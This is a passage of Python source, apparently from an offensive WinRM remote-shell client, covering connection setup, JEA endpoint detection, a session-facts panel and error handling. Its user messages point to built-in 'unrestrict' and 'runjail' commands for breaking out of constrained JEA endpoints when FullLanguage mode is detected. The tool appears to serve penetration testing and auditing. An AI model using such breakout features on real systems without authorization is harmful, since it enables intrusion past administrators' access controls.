            auth=auth,
            encryption=encryption,
            username=args.user,
            password=args.password,
            ssl=args.ssl,
            cert_validation=False,
            path=args.uri,
            negotiate_service=args.spn_prefix,
            negotiate_hostname_override=args.spn_hostname,
            certificate_key_pem=args.priv_key_pem,
            certificate_pem=args.cert_pem,
            user_agent=args.ua,
        ) as wsman:
            r_pool_kwargs = {}
            if args.configuration_name:
                r_pool_kwargs["configuration_name"] = args.configuration_name
            # Connecting to a specific -ConfigurationName means the user is
            # explicitly targeting a (likely JEA) constrained endpoint, same
            # as PowerShell's own Enter-PSSession -ConfigurationName. Rather
            # than probing LanguageMode/cmdlet visibility to guess at this
            # (fragile: a JEA endpoint can report FullLanguage while still
            # hiding cmdlets like Out-String via VisibleCmdlets), just take
            # the user at their word and always use the JEA-safe execution
            # path (add_script + client-side rendering) for that case.
            is_restricted = bool(args.configuration_name)
            # A restricted/JEA pool gets a CAPTURING host so Write-Host and the
            # host-level -WhatIf text (used by the .psrc search and manual vectors)
            # can be surfaced -- they don't come back through any PSRP stream.
            if is_restricted:
                r_pool_kwargs["host"] = _make_capturing_host()
            r_pool = RunspacePool(wsman, **r_pool_kwargs)
            r_pool.open()
            try:
                # A full/normal session always exposes Out-String; only probe
                # (and possibly fall back to client-side rendering) for a
                # restricted JEA endpoint that might hide it.
                out_string_available = True
                language_mode = None
                if is_restricted:
                    log.info(
                        "Using JEA-compatible execution mode for "
                        "configuration_name=%s" % args.configuration_name
                    )
                    language_mode = detect_language_mode(r_pool)
                    log.info("Detected LanguageMode=%s" % language_mode)
                    out_string_available = detect_out_string_available(r_pool)
                    log.info("Detected Out-String available=%s" % out_string_available)

                # One consolidated "session facts" panel instead of a scatter of
                # status lines -- everything the operator needs at a glance, each
                # fact in its own semantic colour so the panel isn't a wall of one hue.
                host_text = f"{args.ip}:{args.port}" + (" (SSL)" if args.ssl else "")
                rows = [
                    ("Host", ui.val(host_text, "val.host")),
                    ("User", ui.val(username, "val.user") if username else None),
                    ("Auth", ui.val(auth, "val.cmd")),
                    (
                        "Mode",
                        ui.val("JEA / constrained", "val.cfg")
                        if is_restricted
                        else ui.val("full session", "val.on"),
                    ),
                    (
                        "Config",
                        ui.val(args.configuration_name, "val.cfg")
                        if is_restricted
                        else None,
                    ),
                    (
                        "LanguageMode",
                        None
                        if not is_restricted
                        else ui.val(
                            str(language_mode),
                            # FullLanguage on a JEA endpoint = breakout possible;
                            # flag it in red to draw the eye.
                            "val.danger"
                            if language_mode == "FullLanguage"
                            else "val.off",
                        ),
                    ),
                    (
                        "Out-String",
                        None
                        if not is_restricted
                        else (
                            ui.val("visible", "val.on")
                            if out_string_available
                            else ui.val("hidden (client-side render)", "val.off")
                        ),
                    ),
                ]
                ui.connection_panel(rows)

                if is_restricted and language_mode == "FullLanguage":
                    ui.line(
                        "info",
                        "FullLanguage detected: even if most cmdlets are hidden by "
                        "this JEA role, raw .NET still works. Try ",
                        ("runjail <command>", "val.cmd"),
                        " for a one-off, ",
                        ("unrestrict", "val.cmd"),
                        " to break out for the whole session, or ",
                        ("jea-audit", "val.cmd"),
                        " to map what's exposed.",
                    )
                elif is_restricted:
                    ui.line(
                        "info",
                        "Run ",
                        ("jea-audit", "val.cmd"),
                        " to map what this endpoint exposes, or ",
                        ("menu", "val.cmd"),
                        " to see available commands.",
                    )

                interactive_shell(
                    r_pool,
                    is_restricted,
                    args.configuration_name,
                    out_string_available,
                    language_mode,
                )
            finally:
                # On a clean exit the server-side shell may already be gone
                # (WinRM idle timeout, or a prior operation reset it); closing
                # it then raises a WSManFault we don't want to surface as an
                # error. Best-effort close, ignore teardown failures.
                try:
                    r_pool.close()
                except Exception as close_err:
                    log.debug("Ignored error closing runspace pool: %s", close_err)
    except (KeyboardInterrupt, EOFError):
        sys.exit(0)
    except WinRMTransportError as wte:
        ui.err("{}".format(wte))
        log.error("WinRM transport error: {}".format(wte))
        sys.exit(1)
    except ConnectionError as ce:
        ui.err(
            "Failed to connect to the remote host: {}:{}".format(args.ip, args.port)
        )
        log.error("Connection error: {}".format(ce))
        sys.exit(1)
    except AuthenticationError as ae:
        ui.err("{}".format(ae))
        log.error("Authentication failed: {}".format(ae))
        sys.exit(1)
    except WSManFaultError as wfe:
        ui.err("{}".format(wfe))
        log.error("WSMan fault error: {}".format(wfe))
        sys.exit(1)
    except Krb5Error as ke:
        ui.err("{}".format(ke))
        log.error("Kerberos error: {}".format(ke))
        sys.exit(1)
    except (OperationNotAvailableError, NoCredentialError) as se:
        ui.err("{}".format(se._context_message))
        ui.err("{}".format(se._BASE_MESSAGE))
        log.error("SpnegoError error: {}".format(se))
        sys.exit(1)
    except SpnegoError as se:
        ui.err("{}".format(se._context_message))
        ui.err("{}".format(se.message))
        log.error("SpnegoError error: {}".format(se))
        sys.exit(1)
    except Exception as e:
        traceback.print_exc()
        log.exception("An unexpected error occurred: {}".format(e), exc_info=True)
        sys.exit(1)
    finally:
        log.info(
            "--- {} ({}) v{} ended ---".format(
                __toolname__, __edition__, __edition_version__
            )
        )
